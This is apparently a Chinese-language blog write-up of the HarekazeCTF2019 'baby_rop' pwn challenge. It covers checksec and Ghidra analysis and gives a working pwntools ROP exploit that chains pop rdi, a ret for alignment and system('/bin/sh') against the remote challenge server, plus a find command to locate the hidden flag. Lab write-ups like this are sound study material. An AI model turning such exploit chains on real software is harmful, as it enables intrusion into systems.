---
title: "pwn解题-[HarekazeCTF2019]baby_rop"
date: 2026-12-05 02:10:36
description: NX 开启、No PIE 的 64 位栈溢出：程序里直接有 system，字符串表里又躺着 /bin/sh，于是用 pop rdi; ret 把 /bin/sh 地址塞进 rdi，再加一个 ret 对齐栈，最后跳 system 拿 shell。
categories: CTF
tags:
  - pwn
  - stack-overflow
  - ret2text
  - 函数传参
---

文件

```text
chall: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 2.6.32, BuildID[sha1]=b5a3b2575c451140ec967fd78cf8a60f2b7ef17f, not stripped
```

checksec file chall

```text
RELRO          Stack Canary     CFI      NX          PIE           RPATH     RUNPATH     Symbols     SafeStack           Stack Clash  W^X Seg  Selfrando     Sanitizers  FORTIFY Lvl  GLIBCXX Assert  FORTIFY  Fortified  Fortifiable  Name
Partial RELRO  No Canary Found  Unknown  NX enabled  PIE Disabled  No RPATH  No RUNPATH  69 symbols  No SafeStack Found  No Probes    Enabled  No Selfrando  None        Unknown      Unknown         No       0          1            chall
```

ghidra

main函数：

![main 函数反编译](/images/posts/baby_rop/image.png)

system参数的地址是0x004005e3

```c
__isoc99_scanf(&DAT_004006c5,local_18);
```

等价于

```c
scanf("%s",local_18);
```

直接找/bin/sh

```bash
strings chall | grep '/bin/sh'
```

果然发现

没啥意外了
先打payload
然后找pop rdi; ret的gadget
接着是rdi（/bin/sh）的地址
然后是system的地址
over
哦，别忘了64位的要加一个ret
找gadget的代码详见：https://silen1.com/2026/12/02/jarvisoj_level2_x64/

写exploit.py

```python
from pwn import *
p = remote("58e7f8b5e5eeab8e4dc0302c.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="58e7f8b5e5eeab8e4dc0302c.tcp-ctf2.dasctf.com")

payload = b'A'*24
payload += p64(0x0000000000400683)
payload += p64(0x0000000000601048)
payload += p64(0x0000000000400479)
payload += p64(0x004005e3)
p.sendline(payload)

p.interactive()
```

其实这道题目非常有意思的是，当你拿到shell的时候，题目把flag藏在某一个目录里了，导致不能直接看到flag

![拿到 shell 后 flag 藏在某个目录](/images/posts/baby_rop/image-1.png)

一开始我非常愚蠢的到处cat，浪费了很多时间
问了一下AI，给了我一个指令find / -type f -iname 'flag*' -exec cat {} \; 2>/dev/null

这个时候我不禁思考：如果没有一个文件名字叫flag，把ctf2{}这种格式的文本藏在一个文件里的大量文本里该怎么办，我依稀记得在pwn.college里好像有类似的挑战，看来Linux知识还是掌握的不好，要去深造深造了

晚安，玛卡巴卡！
